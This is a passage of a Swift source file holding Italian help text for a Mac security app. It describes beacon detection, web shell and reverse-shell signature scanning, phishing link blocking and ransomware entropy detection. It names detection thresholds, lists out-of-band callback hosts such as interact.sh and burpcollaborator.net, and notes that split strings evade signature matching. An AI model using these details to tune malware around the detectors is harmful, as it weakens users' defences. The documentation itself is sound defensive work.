                summary: "Avvisa quando un programma di questo Mac apre di continuo nuove connessioni verso la stessa destinazione a intervalli quasi regolari. Lo fanno i controlli degli aggiornamenti e i client di sincronizzazione, ma anche il malware che chiama il proprio server a tempo: l'avviso dice quindi solo che le connessioni sono periodiche e non blocca nulla. Solo Pro, disattivato di default.",
                details: """
                • Come aprirlo: voce di menu «Rilevamento delle connessioni periodiche (Pro)». È disattivato di default, anche con Pro. Funziona sull'estensione di rete di RoamSwitch (la stessa della protezione link): senza l'estensione approvata non fa nulla (`get_guard_status` lo mostra disattivato, con `system_extension_not_approved` o `system_extension_not_active`).
                • Che cosa conta come periodico: nuove connessioni TCP in uscita di un programma verso una destinazione, con almeno 12 intervalli, un intervallo medio tra 20 secondi e 15 minuti e una dispersione (coefficiente di variazione) di 0,2 al massimo. Dice solo che le connessioni sono periodiche e non indica mai una causa, perché anche i controlli degli aggiornamenti, i client di sincronizzazione e i controlli di stato sono periodici. Non conta UDP (QUIC), non vede un programma che tiene aperta una sola connessione e non segnala gli intervalli irregolari.
                • L'avviso: indica il programma e la destinazione, l'intervallo medio in secondi e il numero di connessioni consecutive, e riporta il percorso del programma, la sua firma (ID team, oppure non firmato), la dispersione, il periodo in minuti e il programma che lo ha avviato. La stessa serie è segnalata al massimo una volta al giorno. Quando ne vengono trovate molte insieme, 5 sono annunciate una per una e le altre in un unico avviso raggruppato. Solo avviso: nulla viene bloccato.
                • Non segnalati fin dall'inizio: i programmi con una firma valida di uno di 30 sviluppatori noti (browser, client di sincronizzazione, posta e messaggistica, programmi di aggiornamento, strumenti per sviluppatori, per esempio Google, Microsoft, Mozilla, Dropbox, Slack, Zoom, Tailscale, Docker, GitHub e Anthropic), i programmi propri di macOS nelle cartelle di sistema e i programmi propri di RoamSwitch. Gli ssh, scp e sftp di Apple che si collegano a intervalli a un indirizzo privato sulla porta 22 restano solo nella cronologia degli avvisi. Le connessioni verso la destinazione di inoltro degli eventi di RoamSwitch sono sempre segnalate e non si possono interrompere, perché una destinazione che non funziona deve essere vista.
                • Interrompere gli avvisi: con i pulsanti dell'avviso, oppure digitando una voce nell'elemento di menu «Notifiche di connessioni periodiche interrotte…». Le voci sono di tre tipi: un ID team di firma (tutti i programmi di quello sviluppatore; la firma deve essere valida), un percorso di programma (esattamente quel percorso) e una destinazione (nome host o indirizzo IP con porta facoltativa, corrispondenza esatta). L'avviso ha un pulsante per l'azienda, uno per il programma e «Interrompi solo questa destinazione».
                • Interrompere per destinazione: «Interrompi solo questa destinazione» interrompe la coppia formata dal programma dell'avviso e da quella destinazione, quindi solo le connessioni di quel programma verso quella destinazione. Quando un programma si collega a molte destinazioni, come un'app che esegue macchine virtuali, non occorre più interrompere l'intero programma. Per un programma che l'avviso non può indicare né con l'ID team né con il percorso (una shell, un interprete o uno strumento di rete come python o curl, oppure un programma sconosciuto), il pulsante interrompe quella destinazione per tutti i programmi.
                • L'elenco degli avvisi interrotti mostra il nome dello sviluppatore come «Nome sviluppatore (ID team …)», oppure «Nome dello sviluppatore sconosciuto (ID team …)» se non è stato trovato. Il nome viene letto dalla firma quando si aggiunge la voce, solo per mostrarlo, e non serve mai per il confronto. Una voce non scade e resta finché non la riprende; l'elenco contiene fino a 64 voci e i pulsanti degli avvisi si possono usare 20 volte al giorno. «Riprendi tutte le notifiche interrotte» nella finestra svuota l'elenco. Un avviso interrotto non viene inviato né registrato nella cronologia degli avvisi.
                • MCP: la voce `beaconPeriodicityWatch` di `get_guard_status` contiene `userExclusionCount` e `userExclusions` (kind, value, il programma abbinato, developerName, addedAt, source), in sola lettura. Tramite MCP non si può interrompere né riprendere nulla. `source` indica come è stata aggiunta la voce (un pulsante della notifica o inserimento manuale); le voci salvate da una versione precedente non lo hanno.
                """,
                recommendation: "Quando compare un avviso, controlli da dove viene il programma e qual è la destinazione. Se lo riconosce, interrompa i suoi avvisi con i pulsanti dell'avviso. Altrimenti guardi il percorso del programma, la sua firma e il programma che lo ha avviato."
            ),
        ]
    }

    // MARK: - Features: malware & web protection

    private static func featuresItMalware() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_webmail_download_guard",
                title: "Protezione Web ed e-mail (Scansione automatica e quarantena dei download) (Pro)",
                summary: "Sorveglia con FSEvents i file salvati da browser, Mail, Slack, Discord e simili, li verifica con una firma statica e ClamAV, e sposta le minacce nel caveau di quarantena.",
                details: """
                • Cartelle monitorate: per impostazione predefinita `~/Downloads`, `~/Desktop`, `~/Documents` e la cartella di download di Mail. Aggiungi o rimuovi cartelle con «⚙️ Gestisci cartelle monitorate…».
                • Origine del download: identificata dall'attributo esteso `com.apple.quarantine` che macOS vi associa.
                • Verifica a due livelli: una verifica di firma statica sul dispositivo (frasi tipiche di reverse shell e simili; funziona anche senza ClamAV) più una scansione ClamAV. Una corrispondenza della firma statica porta alla quarantena indipendentemente dal verdetto di ClamAV, e se ClamAV non concorda, la notifica indica che potrebbe trattarsi di un falso positivo.
                • Quarantena: le minacce vengono spostate in `~/Library/Application Support/RoamSwitch/Quarantine/` (mai eliminate). Se lo spostamento fallisce, la notifica indica che la quarantena è fallita e chiede di eliminare il file manualmente.
                • File di test EICAR: la firma di test standard del settore, innocua, non viene messa in quarantena né bloccata e non genera alcuna notifica; viene solo registrata nella cronologia notifiche (feat_notification_history).
                • Primo accesso alla cartella: prima della richiesta di permesso di macOS, appare un unico avviso che spiega che si tratta di un permesso legittimo per questa funzione di scansione.
                • Avvisi sui modelli in formato Pickle: vedi feat_ai_model_guard.
                """,
                recommendation: "Installa e attiva ClamAV, e aggiungi qualsiasi cartella di download del browser personalizzata alle cartelle monitorate."
            ),
            LocalizedEntry(
                id: "feat_web_rules",
                title: "Rilevamento di web shell e codice web dannoso (PHP / JS / JSP / ASP / .htaccess) (Pro)",
                summary: "Rileva il codice dannoso a livello di applicazione web (web shell, iniettori offuscati, PHP camuffato da immagine, abuso di .htaccess) con un piccolo linguaggio di regole senza espressioni regolari. Anche le cartelle web di sviluppo vengono analizzate ogni giorno e su richiesta.",
                details: """
                • Origine delle regole: tre livelli: le regole integrate nel prodotto, un feed giornaliero firmato (solo ricezione; salvato in `~/Library/Application Support/RoamSwitch/web_rules.json`) e le tue regole (`~/Library/Application Support/RoamSwitch/rules.d/*.json`). I tuoi file di regole vengono letti solo se appartengono a te o a root e non sono scrivibili da gruppo o altri.
                • Controllare ciò che hai scritto: lo JSON Schema di un file di regole si può esportare dalle impostazioni con «Esporta lo schema» (`~/Library/Application Support/RoamSwitch/web_rules.schema.json`). Indicalo al tuo editor per il completamento delle chiavi e gli avvisi sui refusi. «Verifica un file di regole…» mostra, per il file scelto, quante regole sono valide, i refusi (a una chiave sconosciuta si affianca la chiave nota più vicina) e quali regole esistenti sostituirebbe. Quando una regola personale sostituisce una regola integrata o del feed con lo stesso id, le impostazioni lo mostrano come nota, non come avviso.
                • Rilevamento immediato: applicato, nella stessa ispezione statica, ai file web salvati o modificati nelle cartelle sorvegliate dalla Protezione web e posta (feat_webmail_download_guard). A differenza dell'edizione Linux non può bloccare prima dell'accesso; tutto viene rilevato a posteriori (EndpointSecurity non è usato).
                • Cartelle web di sviluppo: `~/Sites`, `/Library/WebServer/Documents`, `~/Herd`, `~/Library/Application Support/Herd`, `/Applications/MAMP/htdocs`, `~/Library/Application Support/Local`, `~/Local Sites`, le cartelle del controllo CVE dei pacchetti e quelle sorvegliate dalla Protezione web e posta vengono analizzate una volta al giorno e su richiesta. L'analisi giornaliera non entra in `node_modules` (dipendenze) né in `.git` (il rilevamento immediato nelle cartelle sorvegliate e un'analisi manuale di una cartella scelta controllano anche `node_modules`). Le cartelle di test come `tests` e `fixtures` non sono soggette alle regole.
                • Cartelle di sessione di PHP: la stessa scansione legge i file `sess_...` nelle cartelle di sessione di PHP (`session.save_path` nel php.ini di Homebrew, MAMP e Herd; se non è impostato, `/tmp`, `/private/var/tmp` e la cartella temporanea; `tmp/php` di MAMP). Una cartella viene elencata, mai percorsa, e i file che non iniziano con `sess_` non vengono aperti. Un file di sessione che mescola codice PHP nel valore di upload_progress è critical; uno con un tag di apertura PHP in un valore di sessione è high. Critical va nel caveau di quarantena; high viene solo notificato.
                • Verifica dei domini: «Verifica dei domini» nelle impostazioni controlla SPF, DMARC, MTA-STS e la scadenza della registrazione dei domini inseriti (fino a 20) e mostra CAA e DNSSEC a titolo informativo. Per impostazione predefinita non interroga nulla e parte solo quando inserite dei domini e premete il pulsante. Il `dig` di questo Mac interroga il resolver per i record TXT, CAA, DS e MX, e `curl` interroga il server RDAP del registro del TLD (dopo aver letto l'elenco pubblico dell'IANA, che non contiene nomi di dominio) e, per un dominio con record MX e TXT `_mta-sts`, l'host mta-sts del dominio stesso. Il risultato compare solo a schermo e non viene salvato né pianificato.
                • Quarantena: per impostazione predefinita solo i rilevamenti critical seguono lo stesso percorso delle altre minacce (spostamento nel caveau di quarantena; ripristino o eliminazione da «Gestisci file in quarantena»). I rilevamenti high producono solo una notifica, l'hook e un elenco nelle impostazioni; il file non viene toccato (si può scegliere anche «Quarantena per critical e high» o «Non mettere in quarantena (solo notifica)»). Medium e low sono solo segnalati e restano nella cronologia notifiche. Un file ripristinato con «Escludi e ripristina» non viene più rilevato dalle regole web (elenco separato dalle esclusioni di ClamAV).
                • Hook dopo il rilevamento: metti un eseguibile in `~/Library/Application Support/RoamSwitch/hooks/post-detection` e viene eseguito a ogni rilevamento, con JSON sullo standard input (condizioni: appartenere a te o a root, non essere scrivibile da gruppo o altri, lo stesso per la cartella superiore; interrotto dopo 30 secondi).
                • Azione sull'account (disattivata per impostazione predefinita): se attivata nelle impostazioni, per un rilevamento il cui file è stato spostato nel caveau di quarantena, viene disattivata la shell di login del proprietario del file (non accade nulla se un rilevamento high è stato lasciato o la quarantena è fallita). Richiede la password di amministratore e non tocca l'utente connesso, root e gli account con UID inferiore a 501. La shell originale viene registrata e si può ripristinare dalle impostazioni.
                • Limiti: un file viene esaminato per intero fino a 64 MB (uno più grande nei primi e negli ultimi 4 MB, un'immagine solo alle estremità) e, poiché il confronto avviene su sequenze fisse di parole, le stringhe spezzate componendo nomi di variabili e simili non vengono seguite.
                """,
                recommendation: "Su un Mac con cartelle web di sviluppo, attiva Pro e lascia le impostazioni predefinite. Un file che ritieni un falso positivo può essere ripristinato dal caveau di quarantena e non verrà più rilevato."
            ),
            LocalizedEntry(
                id: "feat_event_forwarding",
                title: "Inoltro degli eventi (SIEM, syslog, webhook) (Pro, disattivato per impostazione predefinita)",
                summary: "Inoltra gli incidenti e le notifiche registrati da RoamSwitch a destinazioni che inserisci tu (syslog, un file JSON Lines, un webhook firmato). È disattivato per impostazione predefinita e non invia nulla.",
                details: """
                • Cosa viene inviato: solo nome host, ID evento, ora, tipo, gravità, regola, azione eseguita, ID e nome del processo e un riepilogo. Il contenuto dei file, lo schermo e il testo digitato non vengono mai inviati. RoamSwitch non ha alcuna destinazione propria.
                • Destinazioni: syslog (`udp://`, `tcp://`, `tls://`; RFC 5424 o CEF; TCP e TLS con conteggio degli ottetti o a capo), un file JSON Lines (0600, ruotato per dimensione), un webhook firmato (il curl incluso in macOS; indirizzo e chiave HMAC-SHA256 sono nel portachiavi e passati a curl dallo standard input, non come argomenti).
                • TLS: vengono verificati la catena di certificati e il nome host; se non è possibile, non viene inviato nulla. Una CA privata si può indicare con un file PEM; in tal caso è l'unica considerata attendibile.
                • In caso di errore: gli eventi TCP, TLS e webhook vanno in una coda su disco (0600, limitata per dimensione ed età, conservata dopo il riavvio) e vengono reinviati con intervalli crescenti. UDP e file non vengono reinviati. Alla chiusura dell'app gli eventi non ancora inviati restano in coda per le destinazioni che reinviano.
                • Sicurezza: le stringhe decise da un attaccante, come nomi di processo e righe di comando, vengono sottoposte a escape per ogni formato, e i caratteri di controllo come gli a capo diventano `\\xNN`: non si può inserire un record falso.
                • Impostazioni: menu → Protezione dal malware → «Inoltro degli eventi (SIEM)…». «Invia un test» verifica le destinazioni prima di salvare. Funziona solo con una licenza Pro attiva.
                • Differenza con l'edizione Linux: formati, impostazioni, reinvii e classi di indirizzi interni sono gli stessi. Le destinazioni da criterio dell'organizzazione (Fleet) dell'edizione Linux non esistono su Mac.
                • Indirizzi interni: finché «Non inviare a indirizzi interni (loopback, LAN, link-local, metadati cloud)» è attivo, non si invia a una destinazione syslog o webhook con indirizzo interno (inclusi CGNAT e unique local). Un nome host viene risolto prima dell'invio, ogni indirizzo restituito viene controllato e ci si connette solo agli indirizzi controllati. Per inviare a un SIEM nella LAN, aggiungere il suo indirizzo o CIDR in «Destinazioni interne consentite comunque». Per una nuova configurazione è attivo per impostazione predefinita. Una configurazione le cui destinazioni sono state salvate da una versione precedente viene migrata una volta, all'avvio dell'app o quando le impostazioni dell'inoltro vengono rilette: gli indirizzi interni in uso vengono aggiunti a «Destinazioni interne consentite comunque», l'impostazione viene attivata e gli indirizzi aggiunti vengono annotati nella cronologia notifiche (se è avvenuto con l'inoltro disattivato, la nota arriva al prossimo avvio dell'inoltro). Una destinazione scritta come indirizzo viene migrata anche con l'inoltro disattivato. Se una destinazione è scritta come nome, il nome viene risolto e migrato solo quando l'inoltro invia (attivo, con Pro attivo). Se un nome non si risolve, l'impostazione resta disattivata, si riceve un avviso una volta e si riprova al prossimo avvio dell'inoltro. Se poi la si disattiva nelle impostazioni, resta disattivata.
                • Pausa di una destinazione: ogni attesa prima di un nuovo tentativo viene leggermente sfalsata. Quando una destinazione TCP, TLS o webhook fallisce cinque volte di seguito, l'invio verso di essa si sospende per 30 secondi, e la pausa raddoppia finché continua a fallire (al massimo 10 minuti). Gli eventi di quel periodo vanno nella coda dei reinvii, e la finestra delle impostazioni lo indica.
                """,
                recommendation: "Attivalo se hai un SIEM o un server syslog e vuoi conservare gli incidenti anche fuori dal computer. Per un uso solo personale, lascialo disattivato."
            ),
            LocalizedEntry(
                id: "feat_ai_model_guard",
                title: "Avviso di download di un formato di modello IA pericoloso (Pickle / PyTorch) (Pro)",
                summary: "Quando viene scaricato un file modello `.pkl` / `.pickle` / `.pt` da Hugging Face, Civitai o simili, avvisa che il formato Pickle può eseguire codice arbitrario al caricamento, e consiglia SafeTensors / GGUF.",
                details: """
                • Rilevamento: controlla l'estensione dei file scaricati nelle cartelle monitorate dalla Protezione Web ed e-mail (feat_webmail_download_guard).
                • Rischio: il Pickle di Python può eseguire codice arbitrario durante la deserializzazione, quindi il semplice caricamento di un modello dannoso può compromettere il Mac.
                • Comportamento: solo un avviso; il file non viene messo in quarantena (una corrispondenza di ClamAV o della firma statica porta comunque alla quarantena come di consueto).
                """,
                recommendation: "Non caricare modelli Pickle / PyTorch da fonti sconosciute; usa invece modelli `.safetensors` o `.gguf`."
            ),
            LocalizedEntry(
                id: "feat_quarantine_manager",
                title: "Gestione dei file in quarantena (caveau, ripristino, eliminazione, esclusioni dalla scansione)",
                summary: "I file segnalati da ClamAV o dalla verifica di firma statica non vengono mai eliminati; restano nel caveau di quarantena. Il Gestore quarantena consente di vedere il motivo, ripristinare nella posizione originale, eliminare definitivamente, o escludere un percorso dalle scansioni future.",
                details: """
                • Apri: «Protezione malware (XProtect & ClamAV)» → «📦 Gestisci file in quarantena…», oppure «📦 Apri gestione quarantena…» sotto Protezione Web ed e-mail.
                • Posizione: `~/Library/Application Support/RoamSwitch/Quarantine/`, con metadati su percorso originale, nome della minaccia e momento della quarantena. Nulla viene rimosso a meno che tu non scelga esplicitamente Elimina definitivamente.
                • Ripristina: riporta il file nella posizione originale; usalo solo quando sei certo che non sia infetto.
                • Escludi e ripristina: per un falso positivo confermato, ripristina il file ed esclude quel percorso esatto dalle future scansioni ClamAV. Le esclusioni sono elencate sotto «Percorsi esclusi dalle scansioni» nella stessa finestra, dove «Rimuovi esclusione» le annulla.
                • Elimina definitivamente: elimina dopo una conferma. Questa azione non può essere annullata.
                • Lo strumento MCP `get_quarantine_status` elenca i file in quarantena.
                """,
                recommendation: "Elimina i file che non riconosci, e usa «Escludi e ripristina» solo per falsi positivi certi, come i tuoi script o binari di sviluppo."
            ),
            LocalizedEntry(
                id: "feat_xprotect_file_safety",
                title: "Stato di Apple XProtect e verifica sicurezza file/app",
                summary: "Mostra la versione delle definizioni e lo stato della protezione anti-malware integrata di macOS, XProtect, e verifica che un file o un'app qualsiasi sia notarizzato, con quale autorità di firma, con quale Team ID e con l'attributo di quarantena dei download. Disponibile nell'edizione gratuita.",
                details: """
                • Apri: «Protezione malware (XProtect & ClamAV)» → «Apple XProtect (Rilevamento e bonifica malware)» → «Verifica stato XProtect…» / «Verifica sicurezza file/app…».
                • Verifiche: approvato da Apple (Notarizzato/Gatekeeper) o no, autorità di firma, Team ID, l'attributo di quarantena dei download Web (`com.apple.quarantine`), e il percorso.
                • Uso: prima di aprire un'app per la prima volta, conferma che sia stata firmata e notarizzata da uno sviluppatore legittimo.
                """,
                recommendation: "Verifica le app di origine sconosciuta prima di avviarle, e non aprire nulla che non sia approvato o firmato."
            ),
            LocalizedEntry(
                id: "feat_dns_threat_guard",
                title: "Protezione dalle minacce DNS (Blocca malware e C2) (Pro)",
                summary: "Applica un resolver DNS sicuro (Quad9, Cloudflare, AdGuard, CleanBrowsing) in modo che le risoluzioni dei nomi verso server C2 di malware e siti di phishing vengano bloccate già nella fase DNS.",
                details: """
                • Provider: Quad9 (9.9.9.9 / 149.112.112.112), Cloudflare Security (1.1.1.2 / 1.0.0.2), AdGuard DNS (94.140.14.14 / 94.140.15.15, blocca anche pubblicità e tracker), CleanBrowsing Security (185.228.168.9 / 185.228.169.9).
                • Criterio: «Solo su Wi-Fi non attendibile (Consigliato)» oppure «Sempre attivo su tutte le reti (comprese quelle attendibili)».
                • Dettagli interni: l'helper privilegiato cambia i server DNS del servizio di rete attivo e ripristina le impostazioni DHCP/DNS manuali originali quando torni su una rete attendibile.
                • Stato: il menu mostra «🟢 DNS sicuro attivo» o «🏠 Rete attendibile (DNS standard del router)». Quando il DNS sicuro non è in uso, ne indica il motivo (disattivato, provider non raggiungibile da questa rete, in uso il DNS della VPN, il kill switch blocca il traffico e così via). L'audit di sicurezza del Mac e la finestra dello stato di protezione mostrano lo stesso stato.
                • Con una VPN WireGuard connessa: se il suo file di configurazione imposta `DNS`, si usa il DNS della VPN e non il DNS sicuro. Il blocco dei siti dannosi dipende dal DNS della VPN. Il menu e la finestra dello stato di protezione mostrano «In uso il DNS della VPN»; non viene inviata alcuna notifica. Alla disconnessione, il DNS torna automaticamente a quanto previsto dalle impostazioni della protezione dalle minacce DNS. Con una configurazione senza `DNS` e con Tailscale, il DNS sicuro resta in uso.
                """,
                recommendation: "Per evitare il DNS falso sul Wi-Fi pubblico (DNS hijacking) e i domini dannosi, inizia con Quad9 e il criterio riservato a fuori sede."
            ),
            LocalizedEntry(
                id: "feat_passive_link_guard",
                title: "Protezione link (Rileva e blocca connessioni di phishing: estensione di sistema, compatibile DoH, la modalità Avviso fallisce in modo chiuso) (Pro)",
                summary: "Blocca sul dispositivo le connessioni verso siti di phishing e truffa, per qualsiasi browser o app, basandosi su un elenco di minacce di domini di truffa noti e sul rilevamento dell'impersonificazione del marchio. Funziona come un'estensione di sistema per il filtraggio dei contenuti, con un «sinkhole» /etc/hosts come ripiego finché l'estensione non viene approvata.",
                details: """
                • Modalità: «Disattivata», «Chiedi prima (blocca senza risposta)» e «Blocca automaticamente i siti di phishing evidenti (consigliato)» (predefinita). Cambia modalità sotto «Protezione malware» → «Protezione link (rilevamento connessioni di phishing) (Pro)».
                • Cosa viene bloccato: solo i casi evidenti, cioè i domini presenti nell'elenco delle minacce o l'impersonificazione di un nome di marchio con caratteri, cifre, simboli o trattini simili. I trucchi con il marchio in un sottodominio, i TLD ad alto rischio e simili vengono trattati come avvisi. Il motore di verdetto e l'elenco sono condivisi con l'edizione Linux. Un'impersonificazione di marchio viene giudicata così: i caratteri, le cifre e i simboli simili sono ricondotti a lettere ASCII vicine, si tolgono i trattini e gli altri simboli, e il risultato è confrontato con il nome del marchio. Si esamina ogni etichetta dell'host, e un nome in punycode (xn--) è prima riconvertito in Unicode. I marchi protetti sono 51. I nomi sotto il dominio proprio di un marchio, e sotto i domini che solo le istituzioni possono registrare (.go.jp, .lg.jp, .ac.jp, .ed.jp, .gov, .edu, .mil, .gov.uk, .ac.uk), non contano come impersonificazione del marchio.
                • Estensione di sistema (consigliata): l'estensione di sistema per il filtraggio dei contenuti `RoamSwitchLinkFilter` esamina i flussi TCP dopo la risoluzione del nome. Oltre al nome host risolto dal sistema operativo, legge anche l'SNI dal ClientHello TLS, quindi funziona anche se il browser usa il proprio DoH / DoT. In modalità blocco, scarta il QUIC (UDP 443), dove l'SNI non è visibile, così i browser ripiegano su TCP. Il primo utilizzo richiede l'approvazione in Impostazioni di Sistema.
                • Impronta JA3: per le connessioni TLS il cui SNI è stato letto, viene calcolato anche l'hash JA3 del client. Gli aggiornamenti dell'elenco delle minacce non includono un elenco JA3, quindi la decisione si basa solo sul dominio.
                • Server di callback per test di sicurezza: una connessione a server noti come interact.sh, oast.*, burpcollaborator.net, oastify.com, dnslog.cn o ceye.io genera solo una notifica. La connessione non viene mai bloccata né trattenuta, in nessuna modalità. Gli strumenti di test di sicurezza usano questi server per verificare che un attacco sia riuscito.
                • Modalità Avviso (fallisce in modo chiuso): la connessione corrispondente viene messa in pausa e appaiono una notifica Consenti/Blocca e un pannello in primo piano; il flusso riprende o viene scartato in base alla tua risposta. Senza risposta entro circa 8 secondi, la connessione viene bloccata. Questo risultato non viene memorizzato nella cache, quindi il tentativo successivo chiederà di nuovo. Le risposte che dai effettivamente vengono ricordate. La modalità Avviso richiede l'estensione di sistema.
                • Ripiego su hosts: finché l'estensione non è attiva, la modalità blocco fa scrivere all'helper privilegiato i domini come `0.0.0.0` in una sezione gestita di `/etc/hosts`.
                • Elenco minacce: viene recuperato una volta al giorno, solo in ricezione, senza inviare identificatori, e verificato con una chiave dedicata Ed25519 per l'elenco (distinta dalla chiave di aggiornamento dell'app). Disattivare l'«Aggiornamento automatico» significa zero traffico in uscita; i dati inclusi e il rilevamento degli omografi continuano a funzionare.
                • Senza Pro: la modalità viene salvata ma nulla viene bloccato.
                • Se l’estensione di sistema resta in attesa di approvazione per 10 minuti, viene inviata una notifica (al massimo una ogni tre giorni). Durante l’attesa, la voce Protezione link nel menu mostra 🟡 e «estensione di sistema in attesa di approvazione», e linkGuard in `get_guard_status` è partial (motivo system_extension_not_approved). In questo periodo agisce solo l’elenco di /etc/hosts e le connessioni dei browser che cifrano il DNS (DoH) non possono essere fermate. Approvala in Impostazioni di Sistema > Generali > Elementi login ed estensioni.
                """,
                recommendation: "Mantieni il blocco automatico predefinito e approva l'estensione di sistema per la protezione più affidabile. Se uno strumento interno viene bloccato per errore, usa «Consenti una volta (5 min)» nella notifica."
            ),
            LocalizedEntry(
                id: "feat_link_safety_auditor",
                title: "Verifica sicurezza dei link (controllo manuale, Zero Telemetry)",
                summary: "Prima di aprire un URL sospetto, lo analizza interamente sul dispositivo e ne valuta il rischio su una scala di 100 in base a omografi Unicode, impersonificazione di sottodominio, TLD ad alto rischio, HTTP non cifrato, indirizzi IP grezzi, e altro ancora. Disponibile nell'edizione gratuita.",
                details: """
                • Apri: «Protezione malware» → «🔗 Controlla un link manualmente…», oppure lo strumento MCP `audit_url_safety`.
                • Da MCP: lo strumento `audit_url_safety` esegue la stessa analisi, per impostazione predefinita solo su questo Mac. Con «Consenti anche agli strumenti di IA (MCP audit_url_safety) di controllare le destinazioni di reindirizzamento e il DNS dell'e-mail» attivato in questa finestra (disattivato per impostazione predefinita), per il link consegnato da un'IA segue anche i reindirizzamenti, legge la data del certificato e interroga il DNS di un indirizzo e-mail, mai verso un indirizzo interno e al massimo 10 volte al minuto.
                • Indirizzi neutralizzati: puoi incollare un indirizzo scritto come nei report sulle minacce, ad esempio `hxxps://example[.]com`. Viene riportato all'indirizzo originale prima dell'analisi.
                • Omografi: rileva caratteri visivamente simili come lettere cirilliche o greche (Punycode / `xn--`).
                • Impersonificazione di sottodominio: analizza strutture come `apple.com.login-verify.xyz` che incorporano il nome di un grande marchio.
                • TLD ad alto rischio: sottrae punti per i TLD comuni nel phishing usa e getta, come `.xyz`, `.top`, `.tk`, `.icu`.
                • HTTP non cifrato e IP grezzi: avvisa dell'HTTP non cifrato nelle pagine di accesso e degli URL con indirizzo IP nudo.
                • Feed di minacce: se l'host (o un dominio superiore) è nello stesso feed di minacce usato dalla protezione link, il link è valutato come pericoloso e trattato come uno che la protezione bloccherebbe. Il controllo legge solo il file del feed già presente su questo Mac; non scarica nulla.
                • Ambito della comunicazione: gli URL non vengono mai inviati a un'API di analisi esterna, quindi gli URL riservati e i token non arrivano né allo sviluppatore né a un servizio di analisi di terze parti. Solo quando si controlla un link manualmente, viene inviata una richiesta HEAD all'URL inserito e alle destinazioni dei suoi reindirizzamenti per vedere dove porta il link (il corpo della pagina non viene scaricato e non vengono inviati cookie né Referer). Un reindirizzamento verso un indirizzo di questo Mac o della rete interna (loopback, privato, metadati cloud) non viene seguito: il tracciamento si ferma lì e la schermata ne indica il motivo. Quando si controlla un indirizzo e-mail, vengono interrogati anche i record DNS MX, SPF e DMARC del dominio.
                """,
                recommendation: "Non fare clic direttamente sui link sospetti ricevuti via e-mail o chat; verificali prima con la Verifica sicurezza dei link."
            ),
            LocalizedEntry(
                id: "feat_ransomware_canary_guard",
                title: "Rilevamento ransomware tramite file esca e Air-Gap autonomo con congelamento dei processi (Pro)",
                summary: "Posiziona file esca (canarino) nascosti nelle tue cartelle utente. Non appena uno di essi viene modificato, eliminato o rinominato, interrompe automaticamente la rete, rifiuta le connessioni in entrata di condivisione e mette in pausa (SIGSTOP) il processo sospetto.",
                details: """
                • File esca: quattro in `~/Library/Application Support/RoamSwitch/CanaryGuard/`, più file nascosti che iniziano con `.roamswitch_security_canary_do_not_delete` in Documenti, Scrivania, Download e Foto. Lo SHA-256 di ogni file viene registrato come riferimento.
                • Rilevamento: sorveglianza kqueue in tempo reale più un controllo ogni 60 secondi. Un periodo di attesa di 10 secondi per file evita l'elaborazione duplicata di una stessa raffica di eventi. I file reali modificati negli ultimi 60 secondi vengono registrati come possibilmente interessati.
                • Risposta automatica: (1) blocco del firewall applicativo, (2) contenimento Air-Gap (pf blocca tutto il traffico e il Wi-Fi viene disattivato, feat_airgap_containment), (3) le connessioni in entrata a Condivisione file (SMB) e Condivisione schermo vengono rifiutate, (4) il processo sospetto viene messo in pausa con SIGSTOP anziché terminato, (5) avviso urgente e finestra di emergenza in primo piano. Il login remoto (SSH) resta attivo durante l'isolamento; il blocco totale di pf scarta le connessioni da altri computer.
                • Perché mettere in pausa anziché terminare: la rete è già interrotta, quindi un processo in pausa non può causare ulteriori danni. Se si è trattato di un falso positivo, viene ripreso (SIGCONT) al rilascio, senza perdita di dati.
                • Recuperare i file: la finestra di emergenza mostra collegamenti a No More Ransom e alla pagina dell'Agenzia nazionale di polizia del Giappone, che raccolgono strumenti di decifratura gratuiti, e un codice QR del primo (il Mac non può aprirlo durante l'isolamento). Esistono strumenti solo per alcune famiglie il cui funzionamento è stato analizzato, e RoamSwitch non decifra i file da solo.
                • Al rilascio: rete e Wi-Fi vengono ripristinati, il processo in pausa viene ripreso, e i file esca manomessi vengono rigenerati.
                • Rilevamento generico (analisi dell'entropia, Pro): rileva anche la cifratura che non tocca alcun file esca, in base al contenuto di ciò che viene scritto in `Documents`, `Desktop`, `Downloads` e `Pictures`. Conta un file la cui entropia di Shannon sull'intero file è 7,92 o più, e 20 file di questo tipo entro 5 secondi sono trattati come una raffica di cifratura di massa. Per rilevare la cifratura del solo inizio di un file, o di un blocco da 4 KiB o più ogni due, controlla anche ogni finestra da 4 KiB: conta anche un file da 16 KiB o più con almeno due finestre a 7,9 o più. I file che mantengono l'intestazione di un formato compresso (ZIP, PDF, JPEG e simili) vengono saltati. Il controllo a finestre non si applica all'output di compilazione (`.o`, `.a`, `.rlib`, `.rmeta`, `.so`, `.dylib`, `.class`, `.pyc`, `.wasm` e simili) né a ciò che si trova in una cartella `target`. Per i blocchi più piccoli divide anche i primi 256 KiB di un file in finestre da 256 byte: un file da 16 KiB o più conta quando almeno otto blocchi di finestre dall'aspetto casuale (7,0 o più) costituiscono dal 5 al 30 % delle finestre e si ripetono alla stessa distanza di quattro finestre o più, ad esempio 256 byte ogni 2 KiB. Non conta un file le cui finestre dall'aspetto casuale formano un solo tratto continuo, come i dati compressi dentro un PDF o un database. La cifratura di blocchi di soli 16 byte non è vista da nessuno dei due controlli. Per disattivare i due controlli a finestre e tenere quello sull'intero file, esegui `defaults write com.tetsuharu.RoamSwitch RoamSwitch.RansomwareEntropyWindowRule -bool false`. Misurato: nessun rilevamento aggiuntivo su 3.531 file reali di quelle cartelle. Simulando la cifratura del solo inizio e di un blocco ogni due (da 4 KiB o più) su 150 file reali, il valore sull'intero file ne ha rilevati dallo 0 al 35 %, il controllo a finestre il 100 %. Il controllo da 256 byte non ha avuto alcun rilevamento su 1.026.286 file ordinari di un Mac (app, librerie, cache, Homebrew, cartelle di sviluppo) e ha rilevato 150 file reali su 150 in una simulazione che sostituiva 256 byte ogni 2 KiB con byte casuali. Quando poi RoamSwitch chiede conferma con «Un’impostazione di rilevamento è stata modificata fuori dall’app», premi «Usa la modifica»; fino ad allora resta in vigore il valore precedente.
